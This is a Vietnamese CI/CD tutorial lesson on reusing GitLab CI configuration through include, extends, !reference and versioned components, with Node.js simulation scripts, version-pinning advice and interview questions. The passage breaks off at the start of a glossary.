<p>Tệp chính của project <code>labflow</code>, lưu thành <code>chinh.gitlab-ci.yml</code> (trên GitLab thật tên là <code>.gitlab-ci.yml</code>; thay <code>nhom-cua-ban</code> bằng nhóm hoặc tên người dùng của bạn):</p>
<pre><code class="language-yaml">include:
  - project: nhom-cua-ban/ci-templates
    ref: v1.0.0
    file: /mau-node.yml
  - local: /build.yml

test:
  variables:
    TZ: Asia/Ho_Chi_Minh
  rules:
    - if: $CI_COMMIT_BRANCH

lint:
  extends: .node
  stage: test
  before_script:
    - !reference [.node, before_script]
    - node --version
  script:
    - node --check src/server.mjs</code></pre>
<p>Chú ý: tệp chính khai lại job <code>test</code> chỉ với hai khoá. Đó không phải job thứ hai. <strong>Cùng tên thì gộp thành một</strong>. Lưu <code>03-gop.mjs</code> rồi chạy:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import { doc, ghepInclude, jobCuoi } from './mo-phong.mjs';

const mo = (t) =&gt; fs.readFileSync(new URL(&#96;.&#36;{t}&#96;, import.meta.url), 'utf8');
const lay = (muc) =&gt; mo(muc.file ?? muc.local); // ở đây "project khác" là tệp nằm cạnh
const jobs = jobCuoi(ghepInclude(doc(mo('/chinh.gitlab-ci.yml')), lay));

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/includes');
console.log('job sẽ có:', Object.keys(jobs).join(', '));
console.log('&#92;ntest =', JSON.stringify(jobs.test, null, 2));
console.log('&#92;nlint.before_script   =', JSON.stringify(jobs.lint.before_script));
console.log('build.before_script  =', JSON.stringify(jobs.build.before_script));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/includes
job sẽ có: test, build, lint

test = {
  "variables": {
    "NODE_ENV": "test",
    "TZ": "Asia/Ho_Chi_Minh"
  },
  "before_script": [
    "npm ci"
  ],
  "stage": "test",
  "script": [
    "npm test"
  ],
  "rules": [
    {
      "if": "$CI_COMMIT_BRANCH"
    }
  ],
  "image": "node:22",
  "tags": [
    "jgc-lab"
  ]
}

lint.before_script   = ["npm ci","node --version"]
build.before_script  = ["npm ci"]</div>
<p>Đọc kết quả:</p>
<ul>
<li><code>variables</code> gộp: <code>NODE_ENV</code> từ mẫu, <code>TZ</code> từ tệp chính.</li>
<li><code>rules</code> bị <strong>thay trọn</strong>. Hai luật của mẫu biến mất, trong đó có luật cho merge request (yêu cầu gộp nhánh).</li>
<li><code>build</code> nằm ở tệp khác vẫn <code>extends: .node</code> được, vì gộp xong rồi mới giải.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "mình chỉ thêm một luật cho job của mẫu".</strong> Khai <code>rules</code> (hay <code>script</code>) trên job cùng tên là thay cả mảng. Ở ví dụ trên, merge request pipeline sẽ không còn job <code>test</code> theo ý của đội viết mẫu, và không có lỗi nào báo cho bạn. Cách tránh: chép đủ các luật cần giữ, hoặc để đội giữ mẫu tách luật ra một job ẩn rồi bạn ghép bằng <code>!reference</code>; sau đó đọc cấu hình đã ghép trước khi merge. Cách thứ hai viết như sau:</p>
<pre><code class="language-yaml"><span class="tok-comment"># trong tệp mẫu: luật nằm riêng ở job ẩn (job test của mẫu cũng trỏ tới đây)</span>
.luat-test:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH

test:
  rules:
    - !reference [.luat-test, rules]   <span class="tok-comment"># trong .gitlab-ci.yml: chèn hai luật của mẫu</span>
    - if: $CI_COMMIT_BRANCH            <span class="tok-comment"># rồi thêm luật của bạn</span></code></pre>
<p>Sau khi ghép, <code>test</code> có <strong>ba luật</strong> theo đúng thứ tự trên: hai của mẫu, một của bạn. GitLab xét từ trên xuống và dừng ở luật khớp đầu tiên. Đội mẫu sửa <code>.luat-test</code> thì bạn nhận theo khi dùng bản mới. Lưu ý luật <code>$CI_COMMIT_BRANCH</code> đi cùng luật merge request có thể làm <code>test</code> chạy ở cả hai pipeline (nhánh và merge request) khi nhánh đang mở merge request. (Đoạn này cần GitLab, không phải output chạy thật.)</p>
</div>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 · thắng cao nhất</span><span class="lz-v">Khoá viết ngay trên job trong <code>.gitlab-ci.yml</code></span></div>
<div class="lz-layer"><span class="lz-k">2</span><span class="lz-v">Cùng job đó trong tệp include khai SAU</span></div>
<div class="lz-layer"><span class="lz-k">3</span><span class="lz-v">Cùng job đó trong tệp include khai TRƯỚC</span></div>
<div class="lz-layer"><span class="lz-k">4</span><span class="lz-v">Khuôn kéo qua <code>extends</code> (khuôn đứng sau thắng khuôn đứng trước)</span></div>
<div class="lz-layer"><span class="lz-k">5 · yếu nhất</span><span class="lz-v"><code>default</code>: chỉ điền khoá mà job chưa có</span></div>
</div>
<p>Vị trí dòng <code>include</code> trong tệp không đổi gì: tệp được kéo luôn được đọc trước, tệp chính gộp sau. Vài giới hạn nên biết (theo tài liệu): mặc định tối đa 150 include một pipeline, tính cả lồng nhau; thời gian giải toàn bộ tệp tối đa 30 giây; trong mục <code>include</code> không dùng được biến khai ở <code>variables</code> của tệp hay của job.</p>
<p>Không phải lúc nào cũng cần kéo mọi tệp mẫu. <code>include:rules</code> gắn điều kiện cho <em>cả một mục include</em>: điều kiện đúng thì tệp được gộp, sai thì coi như không có dòng đó, các job trong tệp không xuất hiện trong pipeline. Ví dụ chỉ kéo phần deploy khi pipeline chạy cho nhánh <code>main</code>:</p>
<pre><code class="language-yaml">include:
  - local: /deploy.yml
    rules:
      - if: $CI_COMMIT_BRANCH == "main"</code></pre>
<p>(Không chạy trong bài — cần GitLab; <code>deploy.yml</code> là tệp giả định, bản mô phỏng cũng không xử lý <code>rules</code>.) Ở đây dùng được <code>rules:if</code>, <code>rules:exists</code>, <code>rules:changes</code>, và <strong>chỉ một số biến</strong>: include được xét trước khi có job, nên biến khai trong <code>variables</code> của tệp hay của job không dùng được; tra danh sách ở mục "Use variables with include" của tài liệu.</p>
<p><strong>Nếu</strong> mentor chạy pipeline được còn bạn gặp lỗi <code>not found or access denied</code> <strong>thì sao?</strong> Với project riêng tư, GitLab đọc tệp include bằng quyền của <em>người chạy pipeline</em>, và người đó cần ít nhất vai trò Reporter ở project mẫu. Xin quyền, đừng chép tệp mẫu về repo của mình.</p>

<h3>Ghim phiên bản template: tag dời được, SHA thì không</h3>
<p><code>ref</code> không ghi thì GitLab lấy <code>HEAD</code> của project mẫu, tức bản mới nhất của nhánh mặc định. Đội mẫu sửa một dòng là pipeline của bạn đổi, dù repo của bạn không có commit nào. Lưu <code>04-ghim.mjs</code>; nó dùng <code>git</code> thật trên một kho tạm rồi tự xoá:</p>
<pre><code class="language-javascript">// git THẬT trên một kho tạm; phần "pipeline" là MÔ PHỎNG.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';

const kho = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-templates-'));
const env = { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid' };
const git = (...a) =&gt; execFileSync('git', a, { cwd: kho, env, encoding: 'utf8' }).trim();
const ghi = (lenh) =&gt; {
  fs.writeFileSync(path.join(kho, 'node.yml'), &#96;test:&#92;n  script: [&#36;{lenh}]&#92;n&#96;);
  git('add', 'node.yml');
  git('commit', '-qm', lenh);
  return git('rev-parse', 'HEAD');
};
const doc = (ref) =&gt; git('show', &#96;&#36;{ref}:node.yml&#96;);
const lenhCua = (ref) =&gt; doc(ref).match(/&#92;[(.*)&#92;]/)[1];
const bang = (sha) =&gt; {
  for (const [ten, ref] of [['ref: main  ', 'main'], ['ref: v1.0.0', 'v1.0.0'], ['ref: &lt;SHA&gt; ', sha]])
    console.log(&#96;  &#36;{ten} -&gt; &#36;{lenhCua(ref)}&#96;);
};
const toanVen = (chu) =&gt; 'sha256-' + crypto.createHash('sha256').update(chu).digest('base64');

try {
  git('init', '-q', '-b', 'main');
  const a = ghi('npm test');
  git('tag', 'v1.0.0');
  const bamCu = toanVen(doc(a));
  console.log(&#96;commit A = &#36;{a.slice(0, 8)}, gắn tag v1.0.0&#96;);
  const anhChup = lenhCua('main'); // pipeline #1 được tạo lúc này

  const b = ghi('npm run test:moi');
  console.log(&#96;commit B = &#36;{b.slice(0, 8)} đẩy lên main&#96;);
  bang(a);
  console.log('MÔ PHỎNG pipeline dùng ref: main');
  console.log(&#96;  chạy lại MỘT JOB của pipeline #1 -&gt; &#36;{anhChup}&#96;);
  console.log(&#96;  tạo pipeline MỚI                 -&gt; &#36;{lenhCua('main')}&#96;);

  git('tag', '-f', 'v1.0.0', b);
  console.log('Ai đó chạy: git tag -f v1.0.0 (dời tag sang B)');
  bang(a);

  console.log('integrity của bản A:', bamCu);
  console.log('integrity của bản B:', toanVen(doc(b)));
  console.log('khớp?', bamCu === toanVen(doc(b)));
} finally {
  fs.rmSync(kho, { recursive: true, force: true });
}</code></pre>
<div class="out">commit A = 1194d7a7, gắn tag v1.0.0
commit B = 041d837a đẩy lên main
  ref: main   -&gt; npm run test:moi
  ref: v1.0.0 -&gt; npm test
  ref: &lt;SHA&gt;  -&gt; npm test
MÔ PHỎNG pipeline dùng ref: main
  chạy lại MỘT JOB của pipeline #1 -&gt; npm test
  tạo pipeline MỚI                 -&gt; npm run test:moi
Ai đó chạy: git tag -f v1.0.0 (dời tag sang B)
  ref: main   -&gt; npm run test:moi
  ref: v1.0.0 -&gt; npm run test:moi
  ref: &lt;SHA&gt;  -&gt; npm test
integrity của bản A: sha256-KrhCBg/3tqVOnh1jxUlOH9+ZgSRvTJ/6BePubfF2PNY=
integrity của bản B: sha256-S7Qbdq0Lgi4PHMBXNzgEC4qh9N+hUcEvshQyPH4afsU=
khớp? false</div>
<p>(Mã SHA và mã băm là của một lần chạy trên máy soạn; trên máy bạn SHA sẽ khác.) Ba điều rút ra:</p>
<ul>
<li><code>ref: main</code> đổi theo mọi commit mới.</li>
<li>Tag đứng yên <em>cho tới khi có người dời nó</em>. SHA (mã định danh commit, viết đủ 40 ký tự) thì không đổi nội dung được.</li>
<li>Theo tài liệu, <strong>chạy lại một job</strong> không kéo include lần nữa: cả pipeline dùng ảnh chụp lúc tạo. <strong>Chạy pipeline mới</strong> thì kéo lại. Đó là phần mô phỏng ở giữa output.</li>
</ul>
<table>
<thead><tr><th>Cách ghim</th><th>Được gì</th><th>Trả giá</th></tr></thead>
<tbody>
<tr><td>SHA 40 ký tự</td><td>Ổn định nhất</td><td>Khó đọc; phải tự mở merge request nâng cấp</td></tr>
<tr><td>Tag được bảo vệ, ghi đầy đủ <code>refs/tags/v1.0.0</code></td><td>Đọc hiểu ngay</td><td>Chỉ an toàn khi project mẫu chặn dời/xoá tag</td></tr>
<tr><td>Nhánh <code>main</code></td><td>Tự nhận bản vá</td><td>Cũng tự nhận bản hỏng</td></tr>
</tbody>
</table>
<p>Viết tắt <code>v1.0.0</code> có thể trùng cả tên nhánh lẫn tên tag; khi đó GitLab lấy tag. Tài liệu khuyên ghi đủ <code>refs/heads/…</code> hoặc <code>refs/tags/…</code> cho khỏi mơ hồ. Với <code>include:remote</code>, thêm <code>integrity</code>: nội dung tải về khác mã băm thì pipeline hỏng thay vì chạy nội dung lạ.</p>
<pre><code class="language-yaml">include:
  - project: nhom-cua-ban/ci-templates
    ref: refs/tags/v1.0.0
    file: /mau-node.yml
  - remote: https://ci.example.com/mau-node.yml
    integrity: "sha256-KrhCBg/3tqVOnh1jxUlOH9+ZgSRvTJ/6BePubfF2PNY="</code></pre>
<p>(Đoạn này không chạy trong bài — cần GitLab; địa chỉ <code>ci.example.com</code> là giả, chuỗi băm chỉ minh hoạ dạng viết. Tự tính chuỗi cho tệp của bạn: <code>openssl dgst -sha256 -binary tep.yml | openssl base64</code> rồi thêm <code>sha256-</code> ở đầu.)</p>

<h3>CI/CD component: biểu mẫu có ô trống và có phiên bản</h3>
<p><code>include</code> thường kéo cả tệp, muốn đổi gì thì ghi đè theo tên khoá, nghĩa là bạn phải biết ruột của mẫu. <strong>Component</strong> đảo lại: người viết khai rõ những <strong>input</strong> (tham số) được phép truyền. Project component có thư mục <code>templates/</code> (mỗi component là <code>templates/ten.yml</code> hoặc <code>templates/ten/template.yml</code>) và một <code>README.md</code>. Lưu thành <code>node-test.yml</code> (trên GitLab: <code>templates/node-test.yml</code>):</p>
<pre><code class="language-yaml">spec:
  inputs:
    stage:
      default: test
    node:
      options: ["22", "24"]
      default: "22"
    lenh:
      description: Lệnh chạy test
---
"test-node-$[[ inputs.node ]]":
  stage: $[[ inputs.stage ]]
  image: node:$[[ inputs.node ]]
  script:
    - npm ci
    - $[[ inputs.lenh ]]</code></pre>
<p>Phần trên dấu <code>---</code> là phần khai báo (<code>spec</code>). Input như <code>$[[ inputs.node ]]</code> được thay <strong>khi GitLab ghép cấu hình</strong>; biến CI <code>$TEN_BIEN</code> trong <code>script</code> được shell mở <strong>lúc job chạy</strong> (một số chỗ như <code>rules</code>, <code>include</code> đọc biến ngay khi tạo pipeline). Input không có <code>default</code> là bắt buộc; <code>options</code> giới hạn giá trị. Tên job có kèm phiên bản Node để kéo hai lần không đè nhau. Phía người dùng:</p>
<pre><code class="language-yaml">include:
  - component: $CI_SERVER_FQDN/nhom-cua-ban/ci-components/node-test@1.0.0
    inputs:
      lenh: npm test
  - component: $CI_SERVER_FQDN/nhom-cua-ban/ci-components/node-test@1.0.0
    inputs:
      node: "24"
      lenh: npm test</code></pre>
<p><code>$CI_SERVER_FQDN</code> là biến có sẵn chứa tên máy chủ GitLab; chỉ dùng được component trên cùng một GitLab. Lưu <code>06-component.mjs</code> để thử bốn bộ input:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import yaml from 'js-yaml';

const [dau, than] = fs.readFileSync(new URL('node-test.yml', import.meta.url), 'utf8').split(/^---$/m);
const { inputs } = yaml.load(dau).spec;

function dung(truyen) {
  const gia = {};
  for (const [ten, luat] of Object.entries(inputs)) {
    const v = truyen[ten] ?? luat?.default;
    if (v === undefined) throw new Error(&#96;thiếu input bắt buộc "&#36;{ten}"&#96;);
    if (luat?.options &amp;&amp; !luat.options.includes(v)) throw new Error(&#96;input "&#36;{ten}" = "&#36;{v}" không nằm trong options&#96;);
    gia[ten] = v;
  }
  for (const ten of Object.keys(truyen)) if (!(ten in inputs)) throw new Error(&#96;input lạ "&#36;{ten}"&#96;);
  return yaml.load(than.replace(/&#92;$&#92;[&#92;[&#92;s*inputs&#92;.([&#92;w-]+)&#92;s*&#92;]&#92;]/g, (_, ten) =&gt; gia[ten]));
}

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/inputs');
for (const truyen of [{ lenh: 'npm test' }, { node: '24', lenh: 'npm test' }, { node: '18', lenh: 'npm test' }, {}]) {
  console.log(&#96;&#92;ninputs: &#36;{JSON.stringify(truyen)}&#96;);
  try {
    for (const [ten, job] of Object.entries(dung(truyen))) console.log(&#96;  job &#36;{ten}: image=&#36;{job.image} script=&#36;{job.script.join(' ; ')}&#96;);
  } catch (e) {
    console.log(&#96;  LỖI: &#36;{e.message}&#96;);
  }
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/inputs

inputs: {"lenh":"npm test"}
  job test-node-22: image=node:22 script=npm ci ; npm test

inputs: {"node":"24","lenh":"npm test"}
  job test-node-24: image=node:24 script=npm ci ; npm test

inputs: {"node":"18","lenh":"npm test"}
  LỖI: input "node" = "18" không nằm trong options

inputs: {}
  LỖI: thiếu input bắt buộc "lenh"</div>
<p>Lỗi hiện ra trước khi có job nào chạy: đó là cái lợi so với biến môi trường, nơi gõ sai chỉ lộ khi job đã chạy. <code>include:local</code> và <code>include:project</code> cũng truyền được <code>inputs</code> nếu tệp được kéo có khai <code>spec:inputs</code>.</p>
<p>Phần sau <code>@</code> nhận: commit SHA, tag, tên nhánh, hoặc <code>~latest</code> / số phiên bản rút gọn như <code>1</code>, <code>1.2</code> (hai dạng cuối chỉ cho component đã đăng lên CI/CD Catalog, danh mục component của GitLab). Tài liệu khuyên ghim SHA hoặc tag phát hành và tránh <code>~latest</code> vì có thể kéo theo thay đổi phá vỡ.</p>
<p>Để đăng lên Catalog: bật mục "CI/CD Catalog project" trong Settings của project, có mô tả project và README, rồi tạo tag theo semantic versioning (đánh số <code>lớn.nhỏ.vá</code>) cho một job dùng khoá <code>release</code>. Tệp <code>.gitlab-ci.yml</code> của project component tự thử chính nó bằng <code>$CI_COMMIT_SHA</code>:</p>
<pre><code class="language-yaml">include:
  - component: $CI_SERVER_FQDN/$CI_PROJECT_PATH/node-test@$CI_COMMIT_SHA
    inputs:
      lenh: npm test

stages: [test, release]

tao-release:
  stage: release
  image: $RELEASE_CLI_IMAGE
  rules:
    - if: $CI_COMMIT_TAG
  script:
    - echo "Tạo release $CI_COMMIT_TAG"
  release:
    tag_name: $CI_COMMIT_TAG
    description: "Component $CI_COMMIT_TAG"</code></pre>
<p>(Không chạy trong bài — cần GitLab. <code>RELEASE_CLI_IMAGE</code> là biến bạn tự đặt: ảnh công cụ <code>glab</code> ghim một phiên bản cụ thể, tra ở trang tài liệu component. Project này cần thêm <code>package.json</code> và <code>package-lock.json</code> mẫu để <code>npm ci</code> chạy được.)</p>

<h3>Tránh "ma thuật" khó đọc</h3>
<p>Tái sử dụng quá tay thì mở tệp ra không còn thấy gì. Công cụ đầu tiên là GitLab: trong pipeline editor (trình soạn pipeline), tab <strong>Full configuration</strong> hiện bản đã ghép include, extends, anchor. Công cụ thứ hai là một câu hỏi: "khoá này đến từ đâu?". Lưu <code>05-soi.mjs</code> và chạy <code>node 05-soi.mjs test</code>:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import { doc } from './mo-phong.mjs';

// "soi": mỗi khoá của một job đến từ đâu. Dùng: node 05-soi.mjs test
const ten = process.argv[2] ?? 'test';
const TEP = ['mau-node.yml', 'build.yml', 'chinh.gitlab-ci.yml']; // đúng thứ tự gộp
const lop = TEP.map((t) =&gt; [t, doc(fs.readFileSync(new URL(t, import.meta.url), 'utf8'))]);

const nguon = {};
function soi(job, nhan) {
  // cha trước, con sau: ghi sau đè ghi trước
  const cha = lop.flatMap(([, c]) =&gt; [c[job]?.extends ?? []].flat());
  cha.forEach((c) =&gt; soi(c, &#96; (qua extends &#36;{c})&#96;));
  for (const [tep, c] of lop)
    for (const [k, v] of Object.entries(c[job] ?? {})) {
      if (k === 'extends') continue;
      const khoa = v?.constructor === Object ? Object.keys(v).map((x) =&gt; &#96;&#36;{k}.&#36;{x}&#96;) : [k];
      khoa.forEach((x) =&gt; (nguon[x] = tep + nhan));
    }
}
soi(ten, '');
for (const [tep, c] of lop)
  for (const k of Object.keys(c.default ?? {})) nguon[k] ??= &#96;&#36;{tep} (default)&#96;;

console.log('MÔ PHỎNG (không phải GitLab thật) — job:', ten);
for (const [k, v] of Object.entries(nguon)) console.log(&#96;  &#36;{k.padEnd(20)} &lt;- &#36;{v}&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — job: test
  variables.NODE_ENV   &lt;- mau-node.yml (qua extends .node)
  before_script        &lt;- mau-node.yml (qua extends .node)
  stage                &lt;- mau-node.yml
  script               &lt;- mau-node.yml
  rules                &lt;- chinh.gitlab-ci.yml
  variables.TZ         &lt;- chinh.gitlab-ci.yml
  image                &lt;- mau-node.yml (default)
  tags                 &lt;- mau-node.yml (default)</div>
<p>Tám khoá, đến từ hai tệp qua ba đường (viết thẳng, <code>extends</code>, <code>default</code>), cho một job chỉ chạy <code>npm test</code>. Quy ước giữ cho người sau đọc được:</p>
<ul>
<li>Job ẩn đặt tên nói rõ việc: <code>.node</code>, <code>.deploy-ssh</code>, không phải <code>.base2</code>.</li>
<li><code>extends</code> một tới hai tầng; quá ba tầng thì gộp lại.</li>
<li>Tệp mẫu ghi đầu tệp: nó cung cấp job gì, bên dùng được ghi đè khoá nào.</li>
<li>Hạn chế <code>default</code> và <code>variables</code> toàn cục trong tệp mẫu: tài liệu ghi <code>default</code> kéo bằng include áp cho <em>mọi</em> job của pipeline.</li>
<li>Ba dòng lặp lại thì cứ để lặp. Chép ba dòng dễ đọc hơn đuổi theo hai tầng khuôn.</li>
</ul>
<div class="callout warn"><p><strong>Nếu job của bạn trùng tên job trong mẫu thì sao?</strong> GitLab không báo trùng, nó gộp. Bạn tưởng thêm job <code>deploy</code> mới, thực ra đang sửa <code>deploy</code> của mẫu và thừa hưởng <code>rules</code>, <code>environment</code> của nó. Đặt tên job có tiền tố rõ (<code>labflow-deploy</code>) khi không có ý ghi đè.</p></div>

<h3>Góc kẻ xấu: kéo cấu hình là kéo mã chạy cùng bí mật của bạn</h3>
<p>Job đến từ include chạy trên runner của bạn, với biến CI/CD của project bạn. Ai sửa được tệp mẫu thì viết được lệnh chạy trong pipeline của mọi project đang dùng. Tài liệu GitLab so sánh thẳng: về bảo mật, nó giống kéo một thư viện của bên thứ ba.</p>
<p>Chuyện thật cùng kiểu: năm 2021, công ty Codecov công bố script "Bash Uploader" mà khách tải về chạy trong CI đã bị sửa để gửi biến môi trường, trong đó có bí mật, ra ngoài. Khách phải đổi toàn bộ bí mật CI. Đó không phải <code>include:remote</code>, nhưng cùng một bài học: nội dung tải lúc chạy từ nơi bạn không kiểm soát là chuỗi cung ứng của bạn.</p>
<p>Cách phòng: ghim SHA; đọc diff trước khi nâng phiên bản; project mẫu bật nhánh và tag được bảo vệ, bắt buộc review; hạn chế <code>include:remote</code>, nếu buộc phải dùng thì có <code>integrity</code>; không viết bí mật vào tệp mẫu.</p>

<h3>Ba nền đặt cạnh nhau</h3>
<table>
<thead><tr><th>Việc</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Dùng chung giữa repo</td><td>reusable workflow, action</td><td>shared library (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-1-shared-library">bài 5.1</a>)</td><td><code>include</code>, component</td></tr>
<tr><td>Bản chất</td><td>Gọi một job hoặc một bước</td><td>Gọi mã Groovy</td><td>Trộn YAML</td></tr>
<tr><td>Tham số</td><td><code>with:</code></td><td>Tham số hàm</td><td><code>inputs:</code></td></tr>
<tr><td>Ghim</td><td><code>@SHA</code>, <code>@tag</code></td><td><code>@Library('ten@v1')</code></td><td><code>ref:</code>, <code>@phiên-bản</code></td></tr>
</tbody>
</table>

<h3>Chạy thử từng bước 2: trên GitLab.com của bạn</h3>
<p>Tạo thêm một project trống tên <code>ci-templates</code> trên GitLab.com. Giả sử hai thư mục <code>ci-templates</code> và <code>labflow</code> đã clone về, nằm cạnh <code>b73</code> trong <code>jgc-lab</code>:</p>
<pre><code class="language-bash">cd ~/jgc-lab/ci-templates
cp ../b73/mau-node.yml .
git add mau-node.yml && git commit -m "mau node 1.0.0"
git tag v1.0.0 && git push origin HEAD v1.0.0

cd ../labflow
git switch -c thu-include
cp ../b73/chinh.gitlab-ci.yml .gitlab-ci.yml
cp ../b73/build.yml build.yml
<span class="tok-comment"># sửa nhom-cua-ban và ref cho đúng, rồi:</span>
git add .gitlab-ci.yml build.yml && git commit -m "ci: dung template chung"
git push -u origin thu-include</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab hay GitLab Runner) — trên máy bạn, cần thấy:</strong> pipeline của nhánh <code>thu-include</code> có ba job <code>test</code>, <code>lint</code>, <code>build</code> dù tệp chính không viết đủ chúng; tab Full configuration của pipeline editor cho thấy job <code>test</code> chỉ còn một luật <code>$CI_COMMIT_BRANCH</code> và có cả <code>NODE_ENV</code> lẫn <code>TZ</code>. Nếu lệnh <code>npm test</code> hay <code>cp</code> đỏ, kiểm xem repo <code>labflow</code> của bạn có đúng <code>src/</code>, <code>package.json</code>, <code>package-lock.json</code>. <strong>Đạt khi:</strong> đổi tên tag trong <code>ref</code> thành một tag không tồn tại thì không job nào chạy, GitLab báo lỗi cấu hình ở phần include; đổi lại thì xanh.</p></div>

<h3>cuongthai.com: khi nào chưa cần</h3>
<p>cuongthai.com có một VPS, GitHub Actions lo kiểm tra (lint, typecheck) và vài việc phụ; deploy web bằng một script chạy tay. Một repo, một nơi dùng: chép cấu hình vào đúng một tệp là đủ. Bản thân script <code>deploy-nha.sh</code> đã là "tái sử dụng" ở mức đơn giản nhất: một trình tự viết một lần, gọi nhiều lần.</p>
<p>Đáng tách ra khi có từ hai, ba repo cùng cách build (ví dụ nhiều dịch vụ Node của đồ án nhóm SWP391), và có người chịu trách nhiệm giữ mẫu. Không có người giữ thì mỗi repo sẽ ghim một bản cũ khác nhau.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Một nhóm hoặc project riêng chứa template/component, sửa qua merge request có review, phát hành bằng tag và ghi changelog (nhật ký thay đổi).</li>
<li>Project ứng dụng ghim phiên bản; nâng cấp là một merge request riêng, đọc được diff, hỏng thì revert.</li>
<li>Project mẫu có pipeline tự thử trước khi phát hành.</li>
<li>Intern thường được giao: "thêm stage quét cho repo này" (thường là thêm một dòng <code>include</code>), "pipeline đỏ sau khi đội nền tảng đổi mẫu", "bỏ đoạn YAML chép lặp bằng <code>extends</code>". Việc đầu tiên luôn là mở cấu hình đã ghép và ghi lại phiên bản mẫu đang dùng.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1 (intern). "<code>extends</code> khác anchor YAML thế nào?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> anchor do bộ đọc YAML xử lý, chỉ trong một tệp, gộp một tầng; <code>extends</code> do GitLab xử lý, gộp sâu, dùng được qua tệp include.</li>
<li><em>Đào sâu:</em> "Vì sao anchor không qua được include?" Vì mỗi tệp được đọc YAML riêng trước khi gộp.</li>
<li><em>Lỗi hay gặp:</em> nói <code>extends</code> nối thêm lệnh vào <code>script</code>. Mảng bị thay.</li>
</ul>
<p><strong>2 (intern/fresher). "Job trong pipeline không có trong <code>.gitlab-ci.yml</code>. Tìm nó ở đâu?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> xem mục <code>include</code>, mở Full configuration, rồi mở project và đúng <code>ref</code> được ghim.</li>
<li><em>Đào sâu:</em> "Vì sao phải đúng ref?" Vì <code>main</code> của project mẫu có thể khác bản pipeline đang dùng.</li>
<li><em>Lỗi hay gặp:</em> đi tìm trong cài đặt runner. Runner không định nghĩa job.</li>
</ul>
<p><strong>3 (1–2 năm). "Sáng nay pipeline đỏ, repo không có commit mới. Vì sao?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> include theo nhánh hoặc <code>~latest</code>, hoặc tag bị dời; cũng có thể do ảnh Docker, runner, hay thư viện không ghim.</li>
<li><em>Đào sâu:</em> "Vì sao chạy lại job vẫn xanh mà pipeline mới lại đỏ?" Chạy lại job dùng ảnh chụp cũ; pipeline mới kéo include lại.</li>
<li><em>Lỗi hay gặp:</em> bấm chạy lại nhiều lần mà không so cấu hình hai pipeline.</li>
</ul>
<p><strong>4 (3+ năm). "Bạn thiết kế CI dùng chung cho nhiều đội thế nào?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> component nhỏ, input rõ, phiên bản theo semantic versioning, có pipeline tự thử, bên dùng ghim phiên bản, có cách thông báo và hạn bỏ bản cũ.</li>
<li><em>Đào sâu:</em> "Vá bảo mật phải tới mọi project ngay thì sao?" Đổi lại: ghim chặt thì phải có cách mở merge request nâng cấp hàng loạt và theo dõi ai còn bản cũ.</li>
<li><em>Lỗi hay gặp:</em> một tệp mẫu khổng lồ cho mọi loại project, điều khiển bằng hàng chục biến.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node 01-anchor-extends.mjs</code>. Trong <code>neo.gitlab-ci.yml</code>, sửa <code>test-neo</code> thành <code>extends: .chung</code> thay cho dòng <code>&lt;&lt;</code>; đoán dòng <code>variables</code> trước khi chạy lại.</li>
<li>Trong <code>chinh.gitlab-ci.yml</code>, xoá cả khoá <code>rules</code> của <code>test</code> rồi chạy <code>node 03-gop.mjs</code>.</li>
<li>Thêm vào <code>chinh.gitlab-ci.yml</code> job <code>build</code> với đúng một khoá <code>script: [echo thay]</code>; chạy <code>node 05-soi.mjs build</code>. Hoàn tác cả hai sửa đổi (xoá job <code>build</code> vừa thêm, trả lại <code>rules: - if: $CI_COMMIT_BRANCH</code> cho <code>test</code>) trước khi làm bước 5.</li>
<li>Trong <code>node-test.yml</code>, thêm <code>"26"</code> vào <code>options</code> và thêm một bộ <code>{ node: '26', lenh: 'npm test' }</code> vào <code>06-component.mjs</code>.</li>
<li>Làm "Chạy thử từng bước 2" nếu đã có GitLab.com.</li>
</ol><p><strong>Đạt khi:</strong> bước 1 <code>test-neo</code> in <code>NODE_ENV, TZ, DB_HOST</code>; bước 2 <code>test</code> có hai luật, luật đầu chứa <code>merge_request_event</code>; bước 3 dòng <code>script</code> trỏ về <code>chinh.gitlab-ci.yml</code> còn <code>stage</code> vẫn trỏ <code>build.yml</code>; bước 4 in job <code>test-node-26</code>.</p></div>
<p>🛠 Cho đề tài dự án của bạn (mốc chương 7): ghi ra phần nào của pipeline sẽ thành mẫu, bên dùng được đổi gì, và ghim bằng cách nào.</p>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
